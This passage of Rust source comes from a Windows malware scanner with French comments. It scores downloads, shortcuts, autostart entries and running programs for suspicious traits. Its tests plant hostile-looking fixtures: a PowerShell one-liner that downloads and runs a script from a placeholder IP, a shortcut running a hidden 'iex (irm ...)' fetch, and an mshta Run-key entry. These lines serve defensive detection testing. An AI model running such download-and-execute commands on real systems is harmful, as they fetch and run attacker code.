            found.push(clue(25, format!("Type de fichier (.{ext}) rare chez les logiciels honnêtes, courant dans les pièges")));
        }
        if (sort == Sort::Script || disguised) && !is_pe && (close || f.place.loose()) {
            let mut inside = clues::script(&text(data));
            // Un script d'installation rangé avec son logiciel télécharge et lance, lui aussi. Ce
            // qui n'est pas une tromperie ne pèse tout son poids que là où les fichiers arrivent,
            // ou quand le script se lance tout seul.
            if !close && !f.place.delivered() {
                inside.iter_mut().filter(|c| !c.trick).for_each(|c| c.weight /= 2);
            }
            found.extend(inside);
        }
        if sort == Sort::Link
            && let Some(link) = lnk::parse(data)
        {
            let came = zone(f.path).0.then_some("Raccourci venu d'internet qui lance un outil de commande au lieu d'ouvrir un document");
            found.extend(link_clues(&link, came));
        }
        // Une archive, un document, une image de disque : ce qu'ils transportent se juge avant
        // d'être déballé.
        if !is_pe && matches!(sort, Sort::Archive | Sort::Office) {
            if data.starts_with(b"PK\x03\x04") {
                let (carried, sure) = self.carried(reader, zip::View { head: &data[..], tail: &tail[..], size: f.size }, &ext, f.place, close);
                facts.carries = sure;
                found.extend(carried);
            } else if sort == Sort::Office {
                found.extend(macro_clues(&office::macros(data, MACROS)));
            } else if IMAGES.contains(&ext.as_str()) && hits.programs >= 1 && hits.has(Kind::LnkIn) && f.size < 256 << 20 && (f.place.delivered() || close) {
                found.push(clue(50, "Image de disque qui contient un raccourci et un programme : la forme d'un piège, pas celle d'un vrai disque"));
            }
        }
        // La signature coûte cher à vérifier : seulement quand elle peut changer la conclusion.
        let weight: u32 = found.iter().map(|c| c.weight).sum();
        let named = facts.program && (close || f.place != Place::Other && f.place.loose());
        let stolen = if named && f.place != Place::Windows { clues::masquerade(&name) } else { None };
        if facts.program && (close || weight > 0 || stolen.is_some() || !facts.known.is_empty()) {
            let sign = self.trusts.of(f.path);
            match sign.trust {
                Trust::Broken => found.push(clue(40, format!("A été modifié après avoir été signé par {}", if sign.maker.is_empty() { "son éditeur" } else { &sign.maker }))),
                Trust::Refused => found.push(clue(50, format!("Signé avec un certificat que Windows refuse ({})", sign.maker))),
                _ => {}
            }
            if sign.trust != Trust::Windows {
                found.extend(stolen);
            }
            if !sign.good() && ext == "exe" && f.place.loose() && (close || weight >= 20) && system::version_info(f.path).1.to_lowercase().contains("microsoft") {
                found.push(clue(30, "Se dit de Microsoft, mais ne porte pas sa signature"));
            }
            if !sign.good() && !close && weight >= 20 && f.place.loose() {
                // Là où les fichiers arrivent, un programme sans éditeur connu mérite plus de méfiance
                // qu'un logiciel installé depuis longtemps.
                found.push(clue(if f.place.delivered() { 10 } else { 5 }, "Aucune signature d'éditeur reconnue"));
            }
            facts.sign = Some(sign);
        }
        // Ce que les signatures ont reconnu devient un indice comme les autres. Un fichier que
        // Microsoft a signé et que personne n'a touché depuis n'est pas un virus : la signature se trompe.
        let trust = facts.sign.as_ref().map_or(Trust::Unsigned, |s| s.trust);
        let microsoft = facts.program && trust == Trust::Windows;
        for k in &facts.known {
            if microsoft && k.deadly() {
                found.push(trick(35, format!("Une signature y voit « {} » (liste {}), mais Microsoft a signé ce fichier et il est intact : très probablement une fausse alerte", k.name, k.list)));
            } else {
                found.push(clues::known(k, f.place.loose()));
            }
        }
        if microsoft {
            facts.known.retain(|k| !k.deadly());
        }
        // Le deuxième avis : seulement sur ce que nous signalons nous-mêmes.
        if clues::rate(&found, trust) >= clues::CHECK {
            facts.second = self.ask(line, data, f.path);
        }
        if !found.is_empty() {
            // Le deuxième avis a pu garder le contenu : l'empreinte se relit alors sur le fichier.
            facts.sha = if !data.is_empty() && data.len() as u64 >= f.size { sha_of(data) } else { vault::sha256(f.path).unwrap_or_default() };
            facts.source = zone(f.path).1;
        }
        facts.clues = found;
        Look::Facts(facts)
    }

    /// Le niveau que mérite un fichier, et son poids : ce qu'il dit de lui-même, plus le contexte.
    fn verdict(facts: &Facts, context: &[Clue]) -> (Option<Level>, u32) {
        let trust = facts.sign.as_ref().map_or(Trust::Unsigned, |s| s.trust);
        let all: Vec<Clue> = context.iter().chain(&facts.clues).cloned().collect();
        let score = clues::rate(&all, trust);
        let sure = facts.blocked || facts.carries || facts.second == Some(Verdict::Bad) || facts.known.iter().any(Known::deadly);
        (if sure { Some(Level::Danger) } else { clues::level(score) }, score)
    }

    /// Conclut sur un fichier : ce qu'il dit de lui-même, plus ce que le contexte ajoute.
    fn conclude(&self, path: &Path, facts: &Facts, mut context: Vec<Clue>, launch: Option<&Entry>, running: bool) -> Option<Finding> {
        let (level, score) = Self::verdict(facts, &context);
        let level = level?;
        context.extend(facts.clues.iter().cloned());
        let confirmed = facts.second == Some(Verdict::Bad);
        // L'empreinte nomme le fichier : pour le déclarer sûr, ou le retrouver sur un site d'analyse.
        let sha = if facts.sha.is_empty() { vault::sha256(path).unwrap_or_default() } else { facts.sha.clone() };
        let name = if sha.is_empty() { format!("fichier:{}", key(path)) } else { sha.clone() };
        if self.trusted.contains(&name) {
            self.ignored.fetch_add(1, Ordering::Relaxed);
            return None;
        }
        let mut reasons = sorted(context);
        if facts.blocked {
            reasons.insert(0, format!("{} le reconnaît comme dangereux et interdit de l'ouvrir : il s'en occupe déjà", self.antivirus));
        } else if confirmed {
            reasons.push(format!("Deuxième avis : {} le reconnaît lui aussi comme dangereux", self.antivirus));
        } else if facts.second == Some(Verdict::Clean) && level >= Level::Suspect {
            reasons.push(format!("Deuxième avis : {} ne le connaît pas. Ça ne l'innocente pas : c'est le cas de tout programme malveillant récent ou fait sur mesure", self.antivirus));
        }
        self.progress.found.fetch_add(1, Ordering::Relaxed);
        Some(Finding {
            level,
            score: if level == Level::Danger { 100 } else { score },
            title: path.file_name().unwrap_or_default().to_string_lossy().into_owned(),
            path: Some(path.into()),
            reasons,
            sign: facts.sign.clone(),
            size: facts.size,
            modified: facts.modified,
            sha,
            source: facts.source.clone(),
            launch: launch.map(|e| (e.origin, e.name.clone(), e.command.clone())),
            running,
            rule: None,
            fix: None,
            key: name,
        })
    }

    /// Les faits d'un fichier regardé de près, gardés : un même programme sert souvent plusieurs fois.
    fn close_facts(&self, hand: &mut Hand, path: &Path) -> Option<Facts> {
        let k = key(path);
        if let Some(known) = self.known.lock().unwrap_or_else(|e| e.into_inner()).get(&k) {
            return known.clone();
        }
        use std::os::windows::fs::MetadataExt;
        let facts = path.metadata().ok().filter(|m| m.is_file()).and_then(|m| {
            let seen = Seen { path, size: m.file_size(), attrs: m.file_attributes(), modified: m.last_write_time() as i64, place: self.places.find(path) };
            self.facts(hand, &seen, true).facts()
        });
        // Une analyse arrêtée en plein examen n'a rien appris de ce fichier.
        if !self.stopped() {
            self.known.lock().unwrap_or_else(|e| e.into_inner()).insert(k, facts.clone());
        }
        facts
    }

    /// Juge ce qui se lance tout seul : la commande, puis le fichier qu'elle met en route.
    fn launch(&self, hand: &mut Hand, e: &Entry) -> Option<Finding> {
        // Coupé dans la liste « Démarrage » : il ne se lance plus, seul son fichier reste à regarder.
        let cut = match e.origin {
            Origin::Run(source) | Origin::Folder(source) => !crate::startup::is_on(self.bases, source, &e.name),
            _ => false,
        };
        let mut context = if cut { Vec::new() } else { clues::command(&e.command) };
        let replaced = e.name.to_lowercase();
        match e.origin {
            Origin::Debugger if gates().contains(&replaced.as_str()) => {
                context.push(trick(65, format!("Se lance à la place de « {} » : une façon connue d'ouvrir une porte dérobée ou de désarmer le PC", e.name)));
            }
            Origin::Debugger => context.push(clue(15, format!("Se lance à la place de « {} »", e.name))),
            Origin::Logon => context.push(clue(40, "Ajouté aux réglages d'ouverture de session de Windows, là où rien ne s'installe d'ordinaire")),
            Origin::AppInit => context.push(clue(35, "Chargé de force dans presque tous les programmes")),
            Origin::Prompt => context.push(clue(25, "Se lance en douce à chaque ouverture d'une invite de commandes")),
            _ => {}
        }
        // Un outil de Windows n'est qu'un porteur : c'est ce qu'il exécute qui compte.
        // Sur un faux PC, les fichiers du faux Windows tiennent lieu de fichiers signés.
        let tool = e.program.as_ref().is_some_and(|p| self.places.find(p) == Place::Windows && (self.bases.trial.is_some() || self.trusts.of(p).trust == Trust::Windows));
        let subject = if tool { e.payload.as_ref() } else { e.program.as_ref() };
        let Some(path) = subject else {
            if cut {
                return None;
            }
            // Pas de fichier à examiner : seule la commande peut alerter.
            let score = clues::rate(&context, Trust::Unsigned);
            let level = clues::level(score)?;
            let key = format!("commande:{}", sha_of(e.command.as_bytes()));
            if self.trusted.contains(&key) {
                self.ignored.fetch_add(1, Ordering::Relaxed);
                return None;
            }
            self.progress.found.fetch_add(1, Ordering::Relaxed);
            let launch = Some((e.origin, e.name.clone(), e.command.clone()));
            return Some(Finding { level, score, title: e.name.clone(), path: None, reasons: sorted(context), sign: None, size: 0, modified: 0, sha: String::new(), source: String::new(), launch, running: false, rule: None, fix: None, key });
        };
        let facts = self.close_facts(hand, path)?;
        let good = facts.sign.as_ref().is_some_and(Sign::good);
        if facts.program && !good && !cut && !self.sibling(path) {
            if facts.place == Place::Temp {
                context.push(clue(45, "Se lance tout seul depuis un dossier temporaire, sans signature d'éditeur"));
            } else if facts.place.loose() {
                context.push(clue(30, "Se lance tout seul, sans signature d'éditeur, depuis un dossier que n'importe quel programme peut modifier"));
            }
            if e.hidden {
                context.push(clue(15, "Sa tâche planifiée est cachée"));
            }
        }
        self.conclude(path, &facts, context, (!cut).then_some(e), false)
    }

    /// Juge un programme ouvert en ce moment.
    fn running(&self, hand: &mut Hand, path: &Path) -> Option<Finding> {
        let facts = self.close_facts(hand, path)?;
        let mut context = Vec::new();
        let good = facts.sign.as_ref().is_some_and(Sign::good);
        if !good && matches!(facts.place, Place::Temp | Place::Bin) {
            context.push(clue(30, "Tourne en ce moment depuis un dossier temporaire, sans signature d'éditeur"));
        }
        self.conclude(path, &facts, context, None, true)
    }

    fn enters(&self, child: &Path, low: &str) -> bool {
        if low == "system volume information" || self.avoid.iter().any(|a| same(a, child)) {
            return false;
        }
        // WinSxS : les mêmes fichiers que System32, comptés deux fois.
        !(low == "winsxs" && child.parent().is_some_and(|p| self.places.of_dir(p) == Place::Windows))
    }

    fn walk(&self, roots: Vec<Job>, out: &Mutex<Vec<Finding>>) {
        let recent = now() - 180 * DAY;
        disk::pool(roots, self.hands.len(), self.stop, |id, job, buffer, more| {
            let (dir, deep, modules) = match job {
                Job::Batch { dir, place, files } => {
                    for (name, size, attrs, modified) in files {
                        if self.stopped() {
                            return;
                        }
                        let path = dir.join(name);
                        // Relevé avant la lecture : si le fichier change pendant l'examen, il sera rouvert la prochaine fois.
                        let stamp = disk::stamp(&path);
                        if !self.options.again && stamp.is_some_and(|s| self.memo.fresh(&path, s)) {
                            self.kept.fetch_add(1, Ordering::Relaxed);
                            continue;
                        }
                        let seen = Seen { path: &path, size, attrs, modified, place };
                        let look = self.with(id, |hand| self.facts(hand, &seen, false));
                        // Seul un fichier examiné en entier et qui ne mérite aucun signalement est retenu
                        // comme vérifié. Un fichier que l'utilisateur a déclaré sûr n'en fait pas partie :
                        // s'il change d'avis, l'analyse suivante doit le lui remontrer.
                        let clean = match &look {
                            Look::Nothing => true,
                            Look::Facts(f) => f.whole && Self::verdict(f, &[]).0.is_none(),
                            Look::Unread => false,
                        };
                        let facts = look.facts();
                        let finding = facts.as_ref().and_then(|facts| self.conclude(&path, facts, Vec::new(), None, false));
                        if let Some(stamp) = stamp.filter(|_| !self.stopped()) {
                            self.memo.note(&path, clean.then_some(stamp));
                        }
                        if let Some(f) = finding {
                            out.lock().unwrap_or_else(|e| e.into_inner()).push(f);
                        }
                    }
                    return;
                }
                Job::Dir { dir, deep, modules } => (dir, deep, modules),
            };
            let place = self.places.of_dir(&dir);
            let mut files: Vec<Item> = Vec::new();
            let mut count = 0u64;
            let _ = disk::read_dir(&dir, buffer, &mut |e| {
                // Ni lien, ni fichier resté en ligne : le lire le téléchargerait.
                if e.is_link() || e.attrs & REMOTE != 0 {
                    return true;
                }
                let name = from_wide(e.name);
                let text = name.to_string_lossy();
                if e.is_dir() {
                    let low = text.to_lowercase();
                    let child = dir.join(&name);
                    if deep && self.enters(&child, &low) {
                        more.push(Job::Dir { dir: child, deep: true, modules: modules || low == "node_modules" });
                    }
                    return true;
                }
                count += 1;
                if self.wanted(&text, e.size, e.modified.max(e.created) >= recent, place, modules) {
                    files.push((name, e.size, e.attrs, e.modified));
                }
                true
            });
            self.progress.seen.fetch_add(count, Ordering::Relaxed);
            if id == 0 || !files.is_empty() {
                *self.progress.place.lock().unwrap_or_else(|e| e.into_inner()) = dir.to_string_lossy().into_owned();
            }
            let dir = std::sync::Arc::new(dir);
            while !files.is_empty() {
                let rest = files.split_off(files.len().min(BATCH));
                more.push(Job::Batch { dir: dir.clone(), place, files: std::mem::replace(&mut files, rest) });
            }
        });
    }

    fn roots(&self, plan: &Plan, drives: &[Drive]) -> Vec<Job> {
        let mut roots: Vec<(PathBuf, bool)> = match plan {
            Plan::Folder(dir) => vec![(dir.clone(), true)],
            Plan::Full => match &self.bases.trial {
                Some(root) => vec![(root.clone(), true)],
                None => drives.iter().map(|d| (d.root(), true)).collect(),
            },
            Plan::Quick => {
                let b = self.bases;
                let mut roots: Vec<(PathBuf, bool)> = b.folders.iter().cloned().map(|f| (f, true)).collect();
                for root in [Root::Local, Root::Roaming, Root::Low, Root::Data, Root::Temp] {
                    roots.extend(b.of(root).into_iter().map(|d| (d, true)));
                }
                roots.extend(b.of(Root::Windows).into_iter().map(|w| (w.join("Temp"), true)));
                if b.trial.is_none() {
                    roots.extend(std::env::var_os("PUBLIC").map(|p| (p.into(), true)));
                    for d in drives {
                        // Clé USB : en entier. Disque interne : ce qui traîne à sa racine, et sa corbeille.
                        roots.push((d.root(), !d.local));
                        roots.push((d.root().join("$Recycle.Bin"), true));
                    }
                }
                roots
            }
        };
        roots.retain(|r| r.0.is_dir());
        // Un dossier déjà contenu dans un autre serait parcouru deux fois.
        let all = roots.clone();
        let covered = |i: usize, dir: &Path| all.iter().enumerate().any(|(j, (other, deep))| j != i && *deep && (system::below(dir, other) || (j < i && same(dir, other))));
        roots.into_iter().enumerate().filter(|(i, r)| !covered(*i, &r.0)).map(|(_, (dir, deep))| Job::Dir { dir, deep, modules: false }).collect()
    }
}

/// Réunit ce qui a été trouvé deux fois sur le même fichier : au démarrage, ouvert, sur le disque.
fn merge(all: Vec<Finding>) -> Vec<Finding> {
    let mut out: Vec<Finding> = Vec::new();
    for f in all {
        let twin = f.path.as_ref().and_then(|p| out.iter_mut().find(|o| o.path.as_ref().is_some_and(|q| same(p, q))));
        let Some(o) = twin else {
            out.push(f);
            continue;
        };
        let (first, second) = if f.score > o.score { (f.reasons.clone(), std::mem::take(&mut o.reasons)) } else { (std::mem::take(&mut o.reasons), f.reasons.clone()) };
        o.reasons = first;
        for r in second {
            if !o.reasons.contains(&r) {
                o.reasons.push(r);
            }
        }
        o.level = o.level.max(f.level);
        o.score = o.score.max(f.score);
        o.running |= f.running;
        o.launch = o.launch.take().or(f.launch);
        o.sign = o.sign.take().or(f.sign);
    }
    out.sort_by(|a, b| b.level.cmp(&a.level).then(b.score.cmp(&a.score)).then_with(|| a.title.to_lowercase().cmp(&b.title.to_lowercase())));
    out
}

/// Lance une analyse. Ne modifie rien. Le fil qui appelle doit avoir démarré COM.
pub fn run(bases: &Bases, plan: Plan, options: Options, vault: &Vault, stop: &AtomicBool, progress: &Progress) -> Report {
    let hooks = !matches!(plan, Plan::Folder(_));
    run_parts(bases, plan, options, vault, stop, progress, hooks, true)
}

/// L'analyse par morceaux. `hooks` : protections, réglages, lancements automatiques et
/// programmes ouverts. `files` : parcours des dossiers du plan.
#[allow(clippy::too_many_arguments)]
pub fn run_parts(bases: &Bases, plan: Plan, options: Options, vault: &Vault, stop: &AtomicBool, progress: &Progress, hooks: bool, files: bool) -> Report {
    run_with(bases, plan, options, vault, stop, progress, hooks, files, PATIENCE)
}

#[allow(clippy::too_many_arguments)]
fn run_with(bases: &Bases, plan: Plan, options: Options, vault: &Vault, stop: &AtomicBool, progress: &Progress, hooks: bool, files: bool, patience: Duration) -> Report {
    let started = Instant::now();
    let trial = bases.trial.is_some();
    let drives = if trial { Vec::new() } else { system::drives() };
    let mut avoid = if trial { Vec::new() } else { crate::files::vaults() };
    avoid.push(vault.dir().into());
    let siblings = siblings(bases);
    let antivirus = guard::antivirus_name(bases).unwrap_or_else(|| "l'antivirus du PC".into());
    let judge = Judge {
        bases,
        places: Places::of(bases, &drives),
        trusts: Trusts::default(),
        trusted: vault.trusted(),
        siblings,
        antivirus: antivirus.clone(),
        options,
        quick: plan == Plan::Quick,
        chosen: matches!(plan, Plan::Folder(_)),
        patience,
        avoid,
        progress,
        stop,
        unread: AtomicU64::new(0),
        ignored: AtomicU64::new(0),
        slow: AtomicU64::new(0),
        kept: AtomicU64::new(0),
        asked: AtomicU64::new(0),
        agreed: AtomicU64::new(0),
        memo: Memo::load(vault.dir().join("analyse.mem"), (now() / DAY) as u32, crate::marks::VERSION ^ sigs::version()),
        lost: AtomicU32::new(0),
        known: Mutex::default(),
        hands: (0..disk::threads()).map(|_| Mutex::new(None)).collect(),
    };
    let mut report = Report { plan: plan.clone(), engine: antivirus, second: options.second, signatures: sigs::count(), when: now(), ..Default::default() };
    let found = Mutex::new(Vec::new());
    let whole = hooks;
    if whole {
        progress.stage.store(1, Ordering::Relaxed);
        report.shields = guard::shields(bases);
        for o in guard::oddities(bases) {
            let key = format!("regle:{}", o.id);
            if judge.trusted.contains(&key) {
                judge.ignored.fetch_add(1, Ordering::Relaxed);
                continue;
            }
            let Some(level) = clues::level(o.weight) else { continue };
            progress.found.fetch_add(1, Ordering::Relaxed);
            let f = Finding { level, score: o.weight, title: o.title, path: None, reasons: vec![o.detail], sign: None, size: 0, modified: 0, sha: String::new(), source: String::new(), launch: None, running: false, rule: Some((o.id, o.place)), fix: o.fix, key };
            found.lock().unwrap_or_else(|e| e.into_inner()).push(f);
        }
    }
    if whole && !judge.stopped() {
        progress.stage.store(2, Ordering::Relaxed);
        let entries = launch::list(bases);
        report.launches = entries.len();
        disk::pool(entries.iter().collect(), judge.hands.len(), stop, |id, e: &Entry, _, _| {
            if let Some(f) = judge.with(id, |hand| judge.launch(hand, e)) {
                found.lock().unwrap_or_else(|e| e.into_inner()).push(f);
            }
        });
    }
    let mut open: Vec<PathBuf> = Vec::new();
    if whole && !trial && !judge.stopped() {
        progress.stage.store(3, Ordering::Relaxed);
        // L'Optimiseur ne se juge pas lui-même : lancé sans être installé, il tourne souvent d'un dossier temporaire.
        let me = std::env::current_exe().ok();
        for p in system::processes() {
            if !open.iter().any(|o| same(o, &p.path)) && !me.as_ref().is_some_and(|m| same(m, &p.path)) {
                open.push(p.path);
            }
        }
        report.running = open.len();
        disk::pool(open.iter().collect(), judge.hands.len(), stop, |id, path: &PathBuf, _, _| {
            if let Some(f) = judge.with(id, |hand| judge.running(hand, path)) {
                found.lock().unwrap_or_else(|e| e.into_inner()).push(f);
            }
        });
    }
    if files && !judge.stopped() {
        progress.stage.store(4, Ordering::Relaxed);
        judge.walk(judge.roots(&plan, &drives), &found);
    }
    let mut findings = merge(found.into_inner().unwrap_or_else(|e| e.into_inner()));
    for f in &mut findings {
        f.running |= f.path.as_ref().is_some_and(|p| open.iter().any(|o| same(o, p)));
    }
    report.findings = findings;
    report.seen = progress.seen.load(Ordering::Relaxed);
    report.checked = progress.checked.load(Ordering::Relaxed);
    report.bytes = progress.bytes.load(Ordering::Relaxed);
    report.unread = judge.unread.load(Ordering::Relaxed);
    report.slow = judge.slow.load(Ordering::Relaxed);
    report.kept = judge.kept.load(Ordering::Relaxed);
    report.asked = judge.asked.load(Ordering::Relaxed);
    report.agreed = judge.agreed.load(Ordering::Relaxed);
    if files {
        let _ = judge.memo.save();
    }
    report.mute = judge.lost.load(Ordering::Relaxed) > 0 && report.asked == 0 || judge.lost.load(Ordering::Relaxed) >= GONE;
    report.ignored = judge.ignored.load(Ordering::Relaxed);
    report.stopped = judge.stopped();
    report.seconds = started.elapsed().as_secs_f32();
    report
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::engine::FAKE;
    use crate::startup::Source;

    fn clean(root: &Path) {
        let name = root.file_name().unwrap().to_string_lossy().into_owned();
        let _ = winreg::RegKey::predef(winreg::enums::HKEY_CURRENT_USER).delete_subkey_all(format!(r"Software\Optimiseur-essai\{name}"));
        let _ = std::fs::remove_dir_all(root);
    }

    #[test]
    fn places_are_told_apart() {
        let root = PathBuf::from(r"C:\essai-endroits");
        let b = Bases::under(&root);
        let p = Places::of(&b, &[]);
        let at = |path: &str| p.find(&root.join(path));
        assert_eq!(at(r"Maison\Téléchargements\a.exe"), Place::Delivery);
        assert_eq!(at(r"Maison\Bureau\jeux\a.exe"), Place::Delivery);
        assert_eq!(at(r"Maison\Images\a.jpg"), Place::Media);
        assert_eq!(at(r"Maison\AppData\Local\Temp\x\a.exe"), Place::Temp);
        assert_eq!(at(r"Maison\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\a.lnk"), Place::Startup);
        assert_eq!(at(r"Maison\AppData\Roaming\Truc\a.exe"), Place::Data);
        assert_eq!(at(r"ProgramData\Truc\a.exe"), Place::Data);
        assert_eq!(at(r"Windows\System32\a.dll"), Place::Windows);
        assert_eq!(at(r"Windows\Temp\a.exe"), Place::Temp);
        assert_eq!(at(r"Programmes\Jeu\a.exe"), Place::Programs);
        assert_eq!(at(r"Ailleurs\a.exe"), Place::Other);
        assert_eq!(p.find(Path::new(r"D:\$Recycle.Bin\S-1-5\$R1.exe")), Place::Bin);
        assert_eq!(p.find(Path::new(r"D:\autorun.exe")), Place::Delivery);
        assert_eq!(p.find(Path::new(r"D:\Jeux\a.exe")), Place::Other);
        assert!(Place::Data.loose() && Place::Other.loose() && !Place::Programs.loose() && !Place::Windows.loose());
    }

    #[test]
    fn a_fake_pc_is_judged_from_end_to_end() {
        let root = std::env::temp_dir().join(format!("opti-analyse-{}", std::process::id()));
        clean(&root);
        let b = Bases::under(&root);
        let home = root.join("Maison");
        let down = home.join("Téléchargements");
        let hidden = home.join(r"AppData\Roaming\Mises à jour");
        let games = root.join(r"Programmes\Jeu");
        let system = root.join(r"Windows\System32");
        for d in [&down, &hidden, &games, &system, &home.join("Images"), &down.join("node_modules")] {
            std::fs::create_dir_all(d).unwrap();
        }
        let plain = pe::tests::plain();
        let mut infected = plain.clone();
        infected.extend_from_slice(FAKE);
        let dropper = "powershell -NoP -W Hidden -c \"IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.7/a.ps1')\"";
        for (dir, name, content) in [
            (&down, "facture.pdf.exe", plain.as_slice()),
            (&down, "photo de vacances.jpg", plain.as_slice()),
            (&down, "jeu gratuit.exe", infected.as_slice()),
            (&down, "svchost.exe", plain.as_slice()),
            (&down, "outil.exe", plain.as_slice()),
            (&down, "installe.ps1", dropper.as_bytes()),
            (&down, "range.bat", b"@echo off\r\nmove *.jpg Images\r\n".as_slice()),
            (&down, "vraie photo.jpg", &[0xFF, 0xD8, 0xFF, 0xE0].repeat(600)),
            (&down, "notes.txt", &b"rien de special ".repeat(100)),
            (&down.join("node_modules"), "index.js", dropper.as_bytes()),
            (&home.join("Images"), "image.jpg", plain.as_slice()),
            (&hidden, "maj.exe", plain.as_slice()),
            (&hidden, "charge.dll", plain.as_slice()),
            (&hidden, "honnete.exe", plain.as_slice()),
            (&games, "jeu.exe", plain.as_slice()),
            (&system, "cmd.exe", plain.as_slice()),
            (&system, "rundll32.exe", plain.as_slice()),
        ] {
            std::fs::write(dir.join(name), content).unwrap();
        }
        std::fs::write(down.join("Facture.pdf.lnk"), lnk::tests::build(r"C:\Windows\System32\cmd.exe", "/c start /min powershell -w hidden -c \"iex (irm http://203.0.113.7/a)\"", true, true)).unwrap();
        std::fs::write(down.join("Mon jeu.lnk"), lnk::tests::build(r"D:\Jeux\jeu.exe", "", true, false)).unwrap();
        let run = b.create_key(false, r"Software\Microsoft\Windows\CurrentVersion\Run").unwrap();
        run.set_value("Mise à jour", &format!("\"{}\" /silencieux", hidden.join("maj.exe").display())).unwrap();
        run.set_value("Charge", &format!("rundll32.exe \"{}\",Start", hidden.join("charge.dll").display())).unwrap();
        run.set_value("Jeu", &format!("\"{}\"", games.join("jeu.exe").display())).unwrap();
        run.set_value("Lien", &"mshta http://exemple.test/a.hta").unwrap();
        b.create_key(false, r"Software\Microsoft\Windows\CurrentVersion\Policies\System").unwrap().set_value("DisableTaskMgr", &1u32).unwrap();
        let vault = Vault::at(&root.join("quarantaine"));
        let (stop, progress) = (AtomicBool::new(false), Progress::default());
        let report = run_once(&b, Plan::Quick, &vault, &stop, &progress);
        let names: Vec<(&str, Level)> = report.findings.iter().map(|f| (f.title.as_str(), f.level)).collect();
        let level = |title: &str| report.findings.iter().find(|f| f.title == title).unwrap_or_else(|| panic!("{title} absent de {names:?}"));
        assert_eq!(level("jeu gratuit.exe").level, Level::Danger);
        let game = level("jeu gratuit.exe");
        assert!(game.reasons[0].contains("Reconnu par une signature : faux virus d'essai") && game.sha.len() == 64, "{:?}", game.reasons);
        assert!(game.reasons.last().unwrap().contains("Deuxième avis : Antivirus d'essai le reconnaît lui aussi"), "{:?}", game.reasons);
        for suspect in ["facture.pdf.exe", "photo de vacances.jpg", "svchost.exe", "installe.ps1", "Facture.pdf.lnk", "charge.dll", "Lien", "Le Gestionnaire des tâches est bloqué"] {
            assert_eq!(level(suspect).level, Level::Suspect, "{suspect} {:?}", level(suspect).reasons);
        }
        let update = level("maj.exe");
        assert_eq!((update.level, update.launch.as_ref().map(|l| (l.0, l.1.as_str()))), (Level::Check, Some((Origin::Run(Source::User), "Mise à jour"))));
        assert!(level("Lien").path.is_none() && level("Lien").key.starts_with("commande:"));
        assert_eq!(level("Le Gestionnaire des tâches est bloqué").fix, Some(false));
        assert_eq!(report.findings.len(), 10, "{names:?}");
        assert!(report.findings.windows(2).all(|w| w[0].level >= w[1].level));
        assert_eq!((report.count(Level::Danger), report.count(Level::Suspect), report.count(Level::Check)), (1, 8, 1));
        assert!(report.signatures > 3000 && report.second && report.agreed == 1 && !report.mute && !report.stopped && report.launches == 4 && report.shields.len() == 4, "{report:#?}");
        assert!(report.seen >= 16 && report.checked >= 14 && report.bytes > 100_000, "{} vus, {} examinés", report.seen, report.checked);
        // Déclarer sûr : l'élément ne revient plus, qu'il soit un fichier, une commande ou un réglage.
        for title in ["facture.pdf.exe", "Lien", "Le Gestionnaire des tâches est bloqué"] {
            vault.trust(&level(title).key, title).unwrap();
        }
        let again = run_once(&b, Plan::Quick, &vault, &stop, &Progress::default());
        // Trois fichiers ont le même contenu que « facture.pdf.exe » : son empreinte les couvre tous.
        assert!(again.ignored >= 3 && !again.findings.iter().any(|f| ["facture.pdf.exe", "Lien", "Le Gestionnaire des tâches est bloqué"].contains(&f.title.as_str())), "{again:#?}");
        assert!(again.findings.iter().any(|f| f.title == "jeu gratuit.exe"));
        // Un seul dossier : ni réglages, ni démarrage.
        let only = run_once(&b, Plan::Folder(hidden.clone()), &Vault::at(&root.join("vide")), &stop, &Progress::default());
        assert!(only.findings.is_empty() && only.launches == 0 && only.shields.is_empty() && only.checked == 3, "{only:#?}");
        // Tout le faux PC : le jeu installé et les fichiers de Windows ne sont pas inquiétés.
        let full = run_once(&b, Plan::Full, &Vault::at(&root.join("vide")), &stop, &Progress::default());
        assert!(full.findings.len() == 10 && !full.findings.iter().any(|f| ["jeu.exe", "cmd.exe", "outil.exe", "image.jpg", "honnete.exe", "index.js"].contains(&f.title.as_str())), "{:?}", full.findings.iter().map(|f| &f.title).collect::<Vec<_>>());
        // Arrêtée avant de commencer : rien n'est lu.
        stop.store(true, Ordering::Relaxed);
        let none = run_once(&b, Plan::Quick, &vault, &stop, &Progress::default());
        assert!(none.stopped && none.checked == 0 && none.launches == 0);
        clean(&root);
    }

    #[test]
    fn a_slow_second_opinion_does_not_hold_the_analysis() {
        use std::os::windows::fs::FileTimesExt;
        crate::shell::start_com();
        // La liste de signatures se charge une fois : pas pendant ce qui est chronométré plus bas.
        assert!(sigs::count() > 0);
        let root = std::env::temp_dir().join(format!("opti-lent-{}", std::process::id()));
        clean(&root);
        let b = Bases::under(&root);
        let down = root.join(r"Maison\Téléchargements");
        let cache = root.join(r"ProgramData\Cache");
        let pile = root.join("Pile");
        for d in [&down, &cache, &pile] {
            std::fs::create_dir_all(d).unwrap();
        }
        // Sur ce contenu, le faux antivirus met trois secondes à répondre.
        let mut slow = pe::tests::plain();
        slow.extend_from_slice(crate::engine::SLOW);
        let mut bad = pe::tests::plain();
        bad.extend_from_slice(FAKE);
        std::fs::write(down.join("releve.pdf.exe"), &slow).unwrap();
        std::fs::write(down.join("calme.exe"), &slow).unwrap();
        std::fs::write(down.join("jeu gratuit.exe"), &bad).unwrap();
        std::fs::write(cache.join("recente.zip"), b"PK\x03\x04 une archive").unwrap();
        std::fs::write(cache.join("vieille.cab"), b"MSCF une vieille archive").unwrap();
        let old = std::time::SystemTime::now() - Duration::from_secs(400 * 86400);
        std::fs::File::options().write(true).open(cache.join("vieille.cab")).unwrap().set_times(std::fs::FileTimes::new().set_modified(old).set_created(old)).unwrap();
        for i in 0..4 {
            std::fs::write(pile.join(format!("photo{i}.jpg.exe")), &slow).unwrap();
        }
        let vault = Vault::at(&root.join("quarantaine"));
        let stop = AtomicBool::new(false);
        let short = Duration::from_millis(150);
        let all = Options { second: true, again: true };
        // « calme.exe » n'a rien qui alerte : il n'est jamais montré à l'antivirus du PC. Sur
        // « releve.pdf.exe », son avis tarde : le fichier garde le niveau que nous lui donnons.
        let started = Instant::now();
        let quick = run_with(&b, Plan::Quick, all, &vault, &stop, &Progress::default(), true, true, short);
